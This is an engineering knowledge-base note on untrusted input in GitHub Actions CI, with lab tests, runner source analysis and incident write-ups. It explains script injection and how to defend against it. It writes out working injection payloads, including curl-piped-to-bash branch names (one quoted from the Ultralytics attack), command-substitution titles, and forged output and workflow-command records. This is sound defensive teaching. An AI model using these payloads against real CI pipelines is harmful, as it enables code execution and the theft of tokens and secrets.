---
type: concept
track: [sde, distinguished, cloud-ai]
level:
status: solid
last_reviewed:
sources:
  - "https://raw.githubusercontent.com/github/docs/main/content/actions/concepts/security/script-injections.md"
  - "https://raw.githubusercontent.com/github/docs/main/content/actions/reference/security/secure-use.md"
  - "https://raw.githubusercontent.com/github/docs/main/content/actions/reference/workflows-and-actions/workflow-commands.md"
  - "https://raw.githubusercontent.com/github/docs/main/content/actions/reference/workflows-and-actions/events-that-trigger-workflows.md"
  - "https://raw.githubusercontent.com/github/docs/main/content/actions/reference/workflows-and-actions/contexts.md"
  - "https://raw.githubusercontent.com/github/docs/main/content/actions/reference/limits.md"
  - "https://raw.githubusercontent.com/github/docs/main/content/actions/how-tos/write-workflows/choose-what-workflows-do/use-secrets.md"
  - "https://raw.githubusercontent.com/actions/runner/main/src/Runner.Worker/Handlers/ScriptHandler.cs"
  - "https://raw.githubusercontent.com/actions/runner/main/src/Runner.Worker/Handlers/ScriptHandlerHelpers.cs"
  - "https://raw.githubusercontent.com/actions/runner/main/src/Runner.Worker/FileCommandManager.cs"
  - "https://raw.githubusercontent.com/actions/runner/main/src/Runner.Worker/ActionCommandManager.cs"
  - "https://raw.githubusercontent.com/actions/runner/main/src/Runner.Common/Constants.cs"
  - "https://raw.githubusercontent.com/actions/github-script/main/README.md"
  - "https://securitylab.github.com/resources/github-actions-untrusted-input/"
  - "https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/"
  - "https://github.blog/changelog/2020-10-01-github-actions-deprecating-set-env-and-add-path-commands/"
  - "https://github.com/actions/toolkit/security/advisories/GHSA-mfwh-5m23-j46w"
  - "https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2020-15228"
  - "https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2023-49291"
  - "https://github.com/nrwl/nx/security/advisories/GHSA-cxm3-wv7p-598c"
  - "https://blog.yossarian.net/2024/12/06/zizmor-ultralytics-injection"
  - "https://blog.pypi.org/posts/2024-12-11-ultralytics-attack-analysis/"
  - "https://docs.zizmor.sh/audits/"
  - "https://raw.githubusercontent.com/rhysd/actionlint/main/docs/checks.md"
  - "https://git-scm.com/docs/git-check-ref-format"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/echo.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/find.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/xargs.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/basedefs/V1_chap12.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/V3_chap02.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/basedefs/V1_chap03.html"
  - "https://man7.org/linux/man-pages/man2/execve.2.html"
  - "https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html"
  - "https://github.com/actions/runner/releases"
  - "https://raw.githubusercontent.com/uutils/findutils/main/src/find/matchers/mod.rs"
  - "https://raw.githubusercontent.com/uutils/findutils/main/src/xargs/mod.rs"
---

# Untrusted Input in CI

> [!summary] Claim
> A CI step is a shell script whose text the platform assembles before any shell runs, so a value an attacker controls (a pull request title, a branch name, a file name) must reach the script as data in the process environment and never as text pasted into the script.

Part of [Containers, CI, and Cloud](README.md) in [Shell and Unix Engineering](../README.md).

## TL;DR

- Mechanism: GitHub Actions replaces every `${{ ... }}` in a `run:` block with its value as plain text, writes the result to a script file, and only then starts the shell, so quoting in the script cannot defend against what the substitution contains.
- Rule: put the expression in `env:` and read it in the script as a quoted variable, such as `"$TITLE"`; the shell then treats the value as data, whatever characters it holds.
- Trap: `${{ env.TITLE }}` is still template expansion, and the same attacker bytes also break the other channels a step writes to: `GITHUB_OUTPUT` and `GITHUB_ENV` records (a newline forges a second record), workflow commands on stdout (a line starting with `::`), argument lists (a leading `-`), and loops over file names (a newline).
- Portability: the injected payloads use only POSIX shell syntax (`"`, `;`, `$(...)`, `${IFS}`), so choosing `sh` over `bash` is no defense; native zsh is the one measured exception for the `${IFS}` form, and `echo` mangles values differently in every shell family, so print with `printf '%s\n'`.
- When not to use it: an environment variable only protects code that treats the variable as data; `eval`, `bash -c "$X"`, and a `github-script` body that evaluates the value are new sinks, and for an arbitrary multi-line value the environment-file formats are the wrong channel, so write the value to a file.

## Mental model

```mermaid
flowchart LR
    A["Attacker<br/>PR title, branch name,<br/>issue body, file name"] --> B["Event payload<br/>github context"]
    B --> C{"How does the value<br/>reach the step?"}
    C -->|"expression inside run:<br/>text substitution"| D["Script file in RUNNER_TEMP<br/>value is now source code"]
    C -->|"expression in env:<br/>process environment"| E["Shell variable<br/>value stays data"]
    D --> F["bash or sh parses the file<br/>attacker syntax executes"]
    E --> G["Quoted expansion<br/>one word, no re-parse"]
    F --> H["Token, secrets, cache,<br/>later steps"]
    G --> I["Other channels<br/>file commands, stdout,<br/>argv, file names"]
    I --> H
```

The attacker controls fields of the event payload, which the runner exposes as the `github` context (top path).
If the workflow author writes the expression inside `run:`, the platform substitutes the value into the script text, and the shell then parses the attacker's characters as syntax, which leads to the token, the secrets, the caches, and later steps (left branch).
If the author writes the expression in `env:`, the value reaches the shell through the process environment, where a quoted `"$TITLE"` expands to exactly one word (right branch).
The right branch is safe only for the parse step, so the value can still do damage at the places that read the step's output: the environment files, the stdout command scanner, other programs' argument lists, and loops over file names (bottom path).

## How it works

### Where the text becomes code

A `run:` step is not run through `sh -c`.
The runner reads the step's `script` input, writes it to a file named with a fresh GUID and a shell-specific extension (`.sh` for bash and sh) under the runner's temp directory, and starts the shell with that file as an argument (actions/runner `src/Runner.Worker/Handlers/ScriptHandler.cs`, `RunAsync`, read 2026-11-29).
The file is written with `File.WriteAllText` using a UTF-8 encoding without a byte order mark.
The argument templates are in `ScriptHandlerHelpers._defaultArguments`: `bash` is `--noprofile --norc -e -o pipefail {0}`, `sh` is `-e {0}`, and when the step names no shell the runner uses `bash` if it finds one on the path, else `sh`, with the `sh` template (`ScriptHandler.RunAsync`, the default-shell branch).
[[GitHub-Actions-Shells-and-Flags]] covers those shells and flags in depth; the point here is that the shell receives a finished file.

The `${{ ... }}` expressions are evaluated before that file exists.
GitHub's own description is: the `run` command executes within a temporary shell script, and before the script runs the expressions inside `${{ }}` are evaluated and substituted with the resulting values (GitHub docs, "Script injections").
zizmor's documentation states the consequence precisely: template expansions are not syntax-aware, they happen before workflow and job execution, and the expansion appears verbatim in whatever context it was performed in (zizmor audits, `template-injection`).
So the value is not a shell word, a string, or a variable at the moment it is substituted; it is bytes in a source file, and the shell's lexer later decides what they mean.

The GitHub docs example shows the mechanism with a title of `a"; ls $GITHUB_WORKSPACE"`: the `"` closes the string the template opened, the `;` ends the command, and the rest is a new command.
The lab reproduces the same mechanism with a canary file:

```text
title="${{ github.event.pull_request.title }}"      <- template
title="a"; touch canary; : ""                       <- rendered script, value a"; touch canary; : "
```

The same text-substitution rule explains every variant, and none of them needs a space, which matters because a branch name cannot contain one:

| Payload shape | Why it executes | Source |
| --- | --- | --- |
| `a"; cmd; : "` | a closing quote, a separator, then a new command | GitHub docs, lab test 2 |
| `a'; cmd; : '` | single quotes around the expression only change which quote the attacker brings | lab test 5 |
| `$(cmd)` | command substitution runs inside double quotes | Nx advisory (below), lab test 6 |
| backticks around `cmd` | the legacy form of command substitution | GitHub Security Lab, lab test 7 |
| `$(touch${IFS}x)` | `IFS` supplies the blank a branch name may not contain | Security Lab, Ultralytics (below) |
| `$({curl,-sSfL,URL}${IFS}\|${IFS}bash)` | brace expansion supplies the argument separators | Ultralytics (below) |

The last two rows work because git's ref rules forbid only a short list of characters.
`git check-ref-format` forbids ASCII control characters, space, `~`, `^`, `:`, `?`, `*`, `[`, a backslash, the sequences `..` and `@{`, and a few positional rules, and it does not forbid `$`, parentheses, braces, `;`, `"`, `'`, `|`, `&`, `<`, `>`, or `#` (git-check-ref-format documentation).
Measured here with git 2.55.0: `git check-ref-format --branch` accepts `$(touch${IFS}canary)`, `zzz";echo${IFS}"hello";#`, and `$({curl,-sSfL,example.invalid/f.sh}${IFS}|${IFS}bash)`, and rejects `a b` with status 128 (as of 2026-11).

### Which values are attacker-controlled

GitHub's rule of thumb: context properties that end with `body`, `default_branch`, `email`, `head_ref`, `label`, `message`, `name`, `page_name`, `ref`, and `title` are potentially untrusted (GitHub docs, "Script injections").
The less obvious sources are the dangerous ones.
Branch names look constrained but are not, as above.
Email addresses are valid with surprising content: the Security Lab article points out that an address such as `` `echo${IFS}hello`@domain.com `` is valid under RFC 5322 and 6854 and can be both a working mailbox and an injection payload.
Commit messages, author names, and file names in a diff are also free text.
The same article notes that the relevant trigger decides how much an injection is worth: workflows triggered via the `pull_request` event have read-only permissions and no access to secrets, while the permissions differ for triggers such as `issue_comment`, `issues`, and `push`, and for the privileged triggers below (GitHub Security Lab, "Untrusted input").

### The fix, and why it works

Set the expression as the value of an environment variable and use the variable in the script:

```yaml
- name: Check PR title
  env:
    TITLE: ${{ github.event.pull_request.title }}
  run: |
    printf 'title=%s\n' "$TITLE"
```

The platform still evaluates the expression early, but it now stores the result in the step's environment block, which the runner copies into the child's `envp`.
It is no longer part of the script text, so the file the shell parses is identical for every title.
At run time the shell has already tokenized and parsed the script, and only then performs word expansions on each word, so `"$TITLE"` becomes one field that is never tokenized or parsed again (POSIX.1-2024 XCU 2.1 "Shell Introduction", the overview of operations, and XCU 2.6 "Word Expansions"; lab test 3).
The GitHub docs give this as the preferred approach for inline scripts, and the form they call recommended is a JavaScript action that receives the value as an argument, so the value never generates a shell script (GitHub docs, "Secure use reference", "Good practices for mitigating script injection attacks").
`actions/github-script` follows the same pattern: expressions in `script:` are evaluated before the script runs and so "will be evaluated as JavaScript code", and its README tells you to set `env:` and read `process.env` (actions/github-script README, "Passing inputs to the script").

Two details decide whether the fix holds:

- The variable must be read by the shell, not the template.
  `${{ env.TITLE }}` is a template expansion that reads the env context, so it reintroduces the vulnerability; write `"$TITLE"` or `"${TITLE}"` (zizmor `template-injection` remediation, lab test 4).
- On Windows runners the default shell is PowerShell, whose syntax is `${env:VARNAME}` (zizmor); set `shell: bash` or `shell: sh` when a step must be portable across runner operating systems (zizmor remediation note).

### The other channels a step writes to

A step talks to the runner through four channels beyond its exit status, and each has its own parser that untrusted bytes can confuse.

**Environment files.**
`GITHUB_OUTPUT`, `GITHUB_ENV`, and `GITHUB_PATH` name per-step files; `FileCommandManager.InitializeFiles` creates a fresh empty file for each, named with a new GUID suffix, and `ProcessFiles` reads them and applies the records (the docs say the values are visible to subsequent steps) (actions/runner `FileCommandManager.cs`, read 2026-11-29).
For `GITHUB_OUTPUT` and `GITHUB_ENV` the format is parsed by `EnvFileKeyValuePairs`:

- Empty lines are skipped.
- A line is `NAME=VALUE` when the first `=` comes before any `<<`; the value is everything after the first `=`.
- A line is `NAME<<DELIMITER` when `<<` comes first; the value is every following line up to, but not including, the first line that is exactly equal to the delimiter (an ordinal string comparison).
- Anything else throws `Invalid format`, and a heredoc with no closing line throws `Matching delimiter not found`.
- `ProcessFiles` catches the exception, logs `Unable to process file command ... successfully`, and fails the step (`context.CommandResult = TaskResult.Failed`).

So `echo "title=$TITLE" >> "$GITHUB_OUTPUT"` is safe only while `TITLE` has no newline.
A value `x` newline `admin=true` produces two records, and the second is the attacker's (lab test 8).
The documented multi-line form has the same flaw when the delimiter is fixed: the GitHub docs example uses `EOF`, and a value containing a line `EOF` closes the record early (lab test 9).
The docs say so themselves: the delimiter must not occur on a line of its own in the value (GitHub docs, "Workflow commands", Multiline strings).
For a completely arbitrary value they advise against this format and say to write the value to a file instead.
An unbalanced forgery leaves a stray line and fails the step, so a careful attacker closes with a record of their own that absorbs the real terminator (lab tests 9 and 10).
If a fixed format is unavoidable, generate an unpredictable delimiter and fail closed if the value contains it (lab tests 11 and 12; the lab uses 16 bytes from `/dev/urandom`).

`GITHUB_ENV` is a bigger prize than `GITHUB_OUTPUT` because later steps inherit every variable written to it.
The runner blocks one name: `SetEnvFileCommand._setEnvBlockList` contains only `NODE_OPTIONS`, compared ignoring case, matching the docs note that `GITHUB_ENV` cannot set `NODE_OPTIONS` for security reasons.
The block list is identical in runner v2.338.2 (2026-10-26, the latest release as of 2026-11) and in `main`, is present in v2.309.0 (2023-09-07), and is absent in v2.308.0 and v2.300.0 (2022-12-14), so a runner older than v2.309.0 has no block at all (which runner a GitHub Enterprise Server release bundles was not checked) (actions/runner tags, `FileCommandManager.cs`).
The stop-token validation and masking in `ActionCommandManager.cs` read the same in v2.300.0, v2.311.0, and v2.338.2.
Nothing in that file blocks `BASH_ENV`, `LD_PRELOAD`, `PATH`, or `GITHUB_*` names.
`BASH_ENV` is the shell-specific pivot: a non-interactive bash expands the variable and sources the named file before running its script (GNU bash manual, "Bash Startup Files"), so an injected `BASH_ENV` file runs at the start of every later `bash` step; see [[BASH_ENV-and-ENV]] for which shells honor it (lab test 20).
`GITHUB_PATH` is simpler: `AddPathFileCommand.ProcessCommand` takes each non-empty line as a directory to put at the front of `PATH` for later steps, with no validation, so a path written there shadows every later command; see [[PATH-Hijacking]].

**Workflow commands on stdout.**
A line that begins with `::` followed by a command name is parsed by the runner from the step's output: `::error::`, `::warning::`, `::add-mask::`, `::stop-commands::`, and others (GitHub docs, "Workflow commands").
Any untrusted text you print can therefore forge an annotation, register a mask, or, historically, set an environment variable.
CVE-2020-15228 is the original lesson: `@actions/core` before 1.2.6 implemented `addPath` and `exportVariable` over stdout, so a workflow that logged untrusted data could have its `PATH` or environment modified; the runner now refuses `::set-env::` and `::add-path::` unless `ACTIONS_ALLOW_UNSECURE_COMMANDS` is true (`SetEnvCommandExtension.ProcessCommand`; GitHub changelog 2020-10-01; GHSA-mfwh-5m23-j46w).
The changelog's own advice for logging "issue titles, bodies, or commit messages" is to disable command processing first, which is `::stop-commands::TOKEN` followed later by `::TOKEN::`.
The token must be unpredictable: the docs say it must be randomly generated and unique per run, and `ActionCommandManager.ValidateStopToken` rejects an empty token, the string `pause-logging`, and any registered command name unless `ACTIONS_ALLOW_UNSECURE_STOPCOMMAND_TOKENS` is true.
`TryProcessCommand` also registers the token as a command until it is used, and adds a token longer than 6 characters to the secret masker, so the token itself is redacted from the log.
A hard-coded token lets the attacker print `::TOKEN::` themselves and resume command processing, then forge anything (lab tests 14 and 15, against a model of the scanner).
Printing with `printf '%s\n' "$X"` does not help: the content of the line is the attack, not the printing function.

**Argument lists.**
A value starting with `-` is read by most utilities as an option: `sort "$NAME"` with `NAME=-r` sorts stdin in reverse and succeeds, and `sort -- "$NAME"` fails because no file is named `-r` (lab test 17).
POSIX Utility Syntax Guideline 10 says the first `--` argument that is not an option-argument should be accepted as the end of options (POSIX.1-2024 XBD 12.2).
Not every utility follows the guideline; [[Argument-Injection-and-Double-Dash]] covers the ones that need other defenses.

**File names.**
POSIX file names may contain any byte except NUL and `/`, so a newline is legal (POSIX.1-2024 XBD 3.146 "Filename").
`git diff --name-only` output, `find` output, and `ls` output split such a name into two lines, and `for f in $(...)` additionally field-splits on blanks and expands globs (lab test 16: a loop that counts lines sees 3 files where 2 exist).
The robust forms are `find ... -exec cmd {} +`, which never passes the name through a shell, and `find ... -print0 \| xargs -0`; `-print0` and `xargs -0` are specified in POSIX.1-2024 (XCU find, xargs), and the lab asserts both give the correct count.
See [[Hostile-Filenames]], [[find-print0-and-exec-Plus]], and [[xargs-and-Argument-Batching]].

### The privileged triggers

Substitution is the injection; the trigger decides the blast radius.
`pull_request_target` runs in the context of the base repository's default branch rather than the merge commit, which the docs say prevents unsafe head code from stealing secrets, and they warn to avoid it unless needed (GitHub docs, "Events that trigger workflows").
The Security Lab "pwn requests" article and the docs' own `secure-use` page both describe the failure: a `pull_request_target` or `workflow_run` workflow that also checks out untrusted pull request content, or injects its metadata into a script, runs attacker code with a write token and secrets.
The two incidents below combine the injection in this note with exactly that trigger.

## Numbers and limits

| Quantity | Value | Source or lab |
| --- | --- | --- |
| Per-string limit for one argv or envp string, Linux | 32 pages (128 KiB with 4 KiB pages), the kernel constant `MAX_ARG_STRLEN` | execve(2), man7.org |
| Total argv plus envp size, Linux 2.6.23 and later | 1/4 of the soft `RLIMIT_STACK`, capped at 3/4 of 8 MiB, floor of 32 pages | execve(2), man7.org |
| Total argv plus envp, this macOS host | `getconf ARG_MAX` prints 1048576; `ulimit -s` prints 8176 (KiB) | measured here, 2026-11-29 |
| Consequence for the env fix | a value longer than one string limit makes `execve` fail with `E2BIG`, so a huge body needs a file | execve(2) ERRORS |
| GitHub secret size | 48 KB per secret | GitHub docs, "Using secrets" (as of 2026-11) |
| Job summary per step | 1 MiB, at most 20 step summaries displayed per job | GitHub docs, "Workflow commands" (as of 2026-11) |
| Hosted job time limit | 6 hours; self-hosted 5 days | GitHub docs, "Actions limits" (as of 2026-11) |
| Names blocked from `GITHUB_ENV` | 1 (`NODE_OPTIONS`) since runner v2.309.0; none before | runner `FileCommandManager.cs`, v2.338.2 and `main` read 2026-11-29 |
| Characters git refuses in a branch name | control characters, space, `~ ^ : ? * [`, backslash, `..`, `@{` | git-check-ref-format |
| Characters in the Ultralytics payload that git accepts | all of them: `$ ( ) { } , \| ` and the brace list | measured here with git 2.55.0 |
| Stop-token entropy in the lab | 16 random bytes, 128 bits | lab `emit_untrusted.sh`, `emit_output.sh` |
| Lab: lines counted for 2 files, one named with a newline | 3 by lines, 2 by `-exec` and by `-print0` | lab test 16 |
| Lab: records from one output value with a newline | 2 unsafe, 1 with an unpredictable delimiter | lab tests 8 and 11 |

## Portability

The injection payloads run through the shell's own parser, so they are portable by construction.
The table lists what varies, using lab tests 6, 18, 19, and 20 and the cited sources.

| Shell | `$(touch${IFS}x)` inside double quotes | `echo` of the value `a\tb` | `echo` of the value `-n` | `BASH_ENV` sourced by `-c` |
| --- | --- | --- | --- | --- |
| POSIX sh | runs (POSIX.1-2024 XCU 2.6.5 splits `IFS` results) | implementation-defined (XCU echo) | implementation-defined (XCU echo) | not specified |
| macOS bash 3.2 as `/bin/sh` | runs, measured | interprets the backslash, lab test 18 | printed as text, lab test 19 | ignored, lab test 20 |
| bash 5.3 | runs, lab test 6 | prints `a\tb` unchanged, lab test 18 | treated as an option, prints nothing, lab test 19 | sourced, lab test 20 |
| GNU Bash 5.3 in POSIX mode, `xpg_echo` unset | runs | prints `a\tb` unchanged, lab test 18 | treated as an option, lab test 19 | ignored |
| zsh native | does not run: no splitting of `${IFS}`, lab test 6 | interprets the backslash, lab test 18 | treated as an option, lab test 19 | ignored, lab test 20 |
| zsh `--emulate sh` | runs, lab test 6 | prints `a\tb` unchanged, lab test 18 | treated as an option, lab test 19 | ignored, lab test 20 |
| dash | runs, lab test 6 | interprets the backslash, lab test 18 | treated as an option, lab test 19 | ignored, lab test 20 |
| ksh93 | runs, lab test 6 | prints `a\tb` unchanged in ksh93u+ 2012 and ksh93u+m 1.0.10, lab test 18 | treated as an option in both, lab test 19 | ignored, lab test 20 |
| mksh | runs, lab test 6 | interprets the backslash (R59, both images), lab test 18 | treated as an option, lab test 19 | ignored, lab test 20 |
| yash | runs, lab test 6 | interprets the backslash (2.58.1), lab test 18 | printed as text, lab test 19 | ignored, lab test 20 |
| posh | runs, lab test 6 | interprets the backslash (0.14.1), lab test 18 | treated as an option, lab test 19 | ignored, lab test 20 |
| BusyBox ash | runs, lab test 6 | prints `a\tb` unchanged (1.37.0), lab test 18 | treated as an option, lab test 19 | ignored, lab test 20 |

Measured on this macOS host, 2026-11-29: bash 5.3.15, bash 3.2.57 as `/bin/sh`, dash, zsh 5.9.2 native and with `--emulate sh`, and ksh93u+ 2012-08-01.
The cells for mksh, yash, posh, BusyBox ash, and ksh93u+m were measured in the shell matrix's Debian 13 and Alpine 3.22 images on 2026-11-29 (mksh R59 in both images, yash 2.58.1 on Alpine, posh 0.14.1 and ksh93u+m 1.0.10 on Debian, BusyBox ash 1.37.0 in both), and lab tests 18 and 19 assert exactly those results; every column agreed between the two images where a shell is present in both.
On this host, Apple Bash 3.2 uses XSI `echo` in POSIX mode even though `shopt` reports `xpg_echo` unset.
GNU Bash 5.3.20 in POSIX mode showed the same XSI behavior when started with `-O xpg_echo`.
Native Bash is the matrix shell that sources `BASH_ENV` in this test, consistent with the vault's [[BASH_ENV-and-ENV]] lab.
The reason native zsh differs on `${IFS}` is that zsh does not field split an unquoted parameter expansion unless `SH_WORD_SPLIT` is set, which `--emulate sh` sets; that fact is already established for this vault in [[Zsh-versus-POSIX]].
Since the CI shell is almost always bash or dash, the zsh difference matters for developers running a CI script locally, not for the runner.

Utility differences that matter for the fixes:

| Utility feature | GNU, BSD and macOS, BusyBox | Note |
| --- | --- | --- |
| `find -exec cmd {} +` | specified in POSIX.1-2024 XCU find | lab test 16 asserts the count on whatever `find` runs |
| `find -print0`, `xargs -0` | specified in POSIX.1-2024 XCU find and xargs; uutils findutils 0.11.0 (2026-11-02) implements `-print0`, `-exec ... {} +`, and `xargs -0` in its source (`src/find/matchers/mod.rs`, `src/xargs/mod.rs`) | lab test 16 asserts the count; it gave 3, 2, and 2 with macOS find and in the Alpine image (2026-11-29); the uutils binaries were read, not run, here |
| `sort -- -r` ends option parsing | POSIX XBD 12.2 Guideline 10 | lab test 17 asserts a nonzero status and no output |
| `od -An -N16 -tx1 /dev/urandom` for a token | `od` options are POSIX; `/dev/urandom` is not POSIX but present on Linux and macOS | lab `emit_output.sh` |

## Worked example

The lab is [lab](../labs/19-untrusted-input-in-ci/).
`render_step.sh` is a simplified model of the runner's expression substitution: it replaces each `${{ NAME }}` with a value as plain text, and takes the value through the environment because `awk -v` would process backslash escapes in it.
The shell behavior it feeds (quoting, command substitution, `IFS`, `echo`, `BASH_ENV`) is real; the file-command parser `envfile.sh` and the stdout scanner `scan_commands.sh` are simplified models of the runner code cited above, not the runner.

Simplified excerpt of `step_inline.tpl` and `step_env.tpl`:

```sh
# step_inline.tpl: the vulnerable form
title="${{ github.event.pull_request.title }}"
printf 'title=%s\n' "$title"

# step_env.tpl: the fix (TITLE arrives in the environment)
printf 'title=%s\n' "$TITLE"
```

Simplified excerpt of the first two tests in `untrusted-input.bats`:

```bash
@test "inline expansion lets a pull request title run a command" {
  payload='a"; touch canary; : "'
  render step_inline.tpl github.event.pull_request.title "$payload"
  [ ! -e canary ]
  run_lab "$BATS_TEST_TMPDIR/step.sh"
  [ "$status" -eq 0 ]
  [ -e canary ]
  [ "$output" = "title=a" ]
}

@test "an intermediate environment variable keeps the same title as data" {
  payload='a"; touch canary; : "'
  render step_env.tpl github.event.pull_request.title "$payload"
  export TITLE=$payload
  run_lab "$BATS_TEST_TMPDIR/step.sh"
  [ "$status" -eq 0 ]
  [ ! -e canary ]
  [ "$output" = "title=$payload" ]
}
```

Output captured by hand on this host with bash 5.3.15 (`sh render_step.sh ...`, then `bash step.sh`), 2026-11-29:

```text
--- rendered step.sh
title="a"; touch canary; : ""
printf 'title=%s\n' "$title"
--- run
title=a
canary                         <- ls shows the file the payload created
--- env version
title=a"; touch canary; : "     <- the same bytes, printed as data
ls: canary: No such file or directory
```

The output channel, with the unsafe and the safe writer, parsed by the model of the runner's file reader (the lab prints a tab between the name and the value, shown here as <TAB>):

```text
--- unsafe: printf 'title=%s\n' "$VALUE" with VALUE = x newline admin=true
title<TAB>x
admin<TAB>true
--- safe: heredoc form with a 128-bit random delimiter
title<TAB>x<LF>admin=true
```

The stdout channel with a random stop token:

```text
::stop-commands::stopcmd_222df5232471dbe8bcfdc82c02684d98
::error::forged
::stopcmd_222df5232471dbe8bcfdc82c02684d98::
```

The scanner model reports `stop-commands` then `resume` for that log, and `error` for the same payload printed raw.

One run of `LAB_SHELL=bash bats --tap untrusted-input.bats` on this host printed `1..20` and `ok` for all 20 tests, 2026-11-29 (bash 5.3.15), and an independent re-run (before tests 18 and 19 were narrowed to the measured per-shell results, which leaves the bash branches unchanged) gave the same result; the integrator's matrix runs the other shells.

## Pitfalls

> [!warning] A `${{ }}` expression inside `run:`
> Trigger: any untrusted context value written into script text, such as `echo "Validating PR title: ${{ github.event.pull_request.title }}"`.
> Symptom: the Nx workflow did exactly this under `pull_request_target`; a title such as `$(echo "You've been compromised")` executed, and the maintainers believe the `GITHUB_TOKEN` from that run was used to trigger a publish workflow that was altered to send the npm token to a webhook (Nx advisory GHSA-cxm3-wv7p-598c, published 2025-08-27).
> Fix: move the expression to `env:` and read `"$TITLE"`; check with `actionlint` ("is potentially untrusted. avoid using it directly in inline scripts") and `zizmor`'s `template-injection` audit.

> [!warning] A branch name used in a script
> Trigger: `git pull origin ${{ github.head_ref || github.ref }}` in a workflow that runs on `pull_request_target`.
> Symptom: Ultralytics PR #18020 had the branch name `$({curl,-sSfL,raw.githubusercontent.com/ultralytics/ultralytics/<commit>/file.sh}${IFS}|${IFS}bash)`; the brace expansion and `${IFS}` avoid every blank a branch name may not have.
> PyPI's analysis lists the compromised releases as 8.3.41, 8.3.42, 8.3.45, and 8.3.46 and says the first set was published through the real workflow after the build phase was attacked through the GitHub Actions cache, and the second set used an API token that was still available to the workflow (PyPI blog, 2024-12-11; the zizmor author's reading is that the injection was the branch-name step, and that the cache poisoning followed it, which is hedged in that post).
> Fix: pass `github.head_ref` through `env:`; stop using `pull_request_target` for jobs that run any text from the pull request.
> The same class is CVE-2023-49291: `tj-actions/branch-names` referenced `github.event.pull_request.head.ref` and `github.head_ref` inside a `run` step and was fixed in 7.0.7 (NVD, published 2023-12-05).

> [!warning] `${{ env.X }}` is not an environment variable read
> Trigger: setting `env: X: ${{ github.event.issue.title }}` and then writing `"${{ env.X }}"` in the script.
> Symptom: the expression `env.X` is evaluated by the template engine into the script text, so the payload runs exactly as in the unfixed form (lab test 4).
> Fix: write `"$X"` so the shell, not the template, reads the variable.

> [!warning] Quoting the expression
> Trigger: believing `title="${{ ... }}"` or `title='${{ ... }}'` is safe because the expression sits inside quotes.
> Symptom: the attacker supplies the closing quote (lab tests 2 and 5), and inside double quotes `$(...)` and backticks still run (lab tests 6 and 7).
> Fix: no amount of quoting works for text substitution; use the environment.

> [!warning] Re-parsing the variable
> Trigger: `eval "$TITLE"`, `bash -c "$TITLE"`, `sh -c "echo $TITLE"`, `xargs sh -c "$TITLE"`, or an unquoted `$TITLE` in a position where it is split and globbed.
> Symptom: the value that was data becomes syntax again; the environment indirection protected only the first parse.
> Fix: never pass a value to `eval` or `-c` as the script; pass it as a positional parameter instead (`sh -c 'use "$1"' sh "$TITLE"`), and quote it; see [[The-eval-Builtin]] and [[eval-and-sh-c]].

> [!warning] A value that starts with a dash
> Trigger: `git checkout "$BRANCH"`, `sort "$NAME"`, `rm $FILE` with an attacker-chosen name.
> Symptom: the utility reads the value as an option (lab test 17: `sort -r` reads stdin and succeeds), which can change what it does without any shell syntax at all.
> Fix: put `--` before untrusted operands where the utility supports it, or prefix relative paths with `./`; never apply a `./` prefix to an absolute path; see [[Argument-Injection-and-Double-Dash]].

> [!warning] Newlines in `GITHUB_OUTPUT` and `GITHUB_ENV`
> Trigger: `echo "title=$TITLE" >> "$GITHUB_OUTPUT"`, or the documented `EOF` heredoc with an arbitrary value.
> Symptom: a newline in the value starts a new record, so the attacker can set outputs or, in `GITHUB_ENV`, environment variables such as `BASH_ENV` or `PATH` for the rest of the job (lab tests 8, 9, and 20).
> Fix: write only values you control; for arbitrary text use a random delimiter that you verify is absent from the value, or write the value to a file in `RUNNER_TEMP` and pass the path.

> [!warning] Logging untrusted text with a fixed stop token
> Trigger: wrapping output in `::stop-commands::mytoken` with a constant token committed in the workflow file.
> Symptom: the attacker prints `::mytoken::` in the logged text, resumes processing, and then emits any command (lab test 15).
> Fix: generate the token per run with `od -An -N16 -tx1 /dev/urandom` and discard the `echo` form; remember the runner already rejects empty, `pause-logging`, and command-name tokens.

> [!warning] Using `echo` for an untrusted value
> Trigger: `echo "$TITLE"` where the value is `-n`, `-e`, or contains a backslash.
> Symptom: bash prints `a\tb` unchanged, dash and native zsh turn the backslash sequence into a tab, and a value `-n` vanishes in bash, dash, and zsh but is printed by macOS `/bin/sh` and yash (lab tests 18 and 19; POSIX leaves both implementation-defined).
> Fix: `printf '%s\n' "$TITLE"`; see [[printf-versus-echo]].

> [!warning] Looping over names from a command substitution
> Trigger: `for f in $(git diff --name-only)` or `for f in $(find ...)`.
> Symptom: a file named `a` newline `b` is processed as two files `a` and `b`, and a name with spaces or glob characters is mangled (lab test 16 counts 3 files where 2 exist).
> Fix: `find ... -exec ... {} +`, `-print0 | xargs -0`, or `git diff -z` read with a NUL-aware loop; see [[Hostile-Filenames]].

> [!warning] Treating secret masking as a boundary
> Trigger: relying on the log redactor after untrusted code runs.
> Symptom: the docs say redaction needs an exact match and "is not guaranteed", and the Security Lab article shows that `echo ${SOME_SECRET:0:4}` style slicing defeats it; a secret inlined as `${{ secrets.X }}` also sits in plaintext in the script file on disk (GitHub docs, "Secure use reference"; GitHub Security Lab).
> Fix: assume that code running in the job can read every secret the job has; give the injectable job no secrets (see Security and robustness).

## Security and robustness

**Threat model.**
The attacker controls some event fields and nothing else; the goal is to turn that into code execution in a job that holds something worth taking: a write-scoped `GITHUB_TOKEN`, repository or environment secrets, an OIDC identity, or a writable cache.
The cost to the attacker is one pull request, issue, comment, or branch.
The Ultralytics case shows the second-order step: code execution in a privileged job was used to poison a cache that a later release build restored, so the first malicious release did not need a leaked publishing secret (a stolen API token was used for the second wave).
The GitHub docs say the same about jobs in a workflow: the individual jobs can interact with and compromise other jobs, for example by reading the environment variables used by a later job or by writing files to a shared directory that a later job processes (GitHub docs, "Secure use reference", "Using third-party actions").

**Layers, in order of value.**

1. Remove the injection: no `${{ }}` of an untrusted context inside any script text, including `run:`, the `script:` of `github-script`, and a composite action's `run:` steps (GitHub docs, "Script injections").
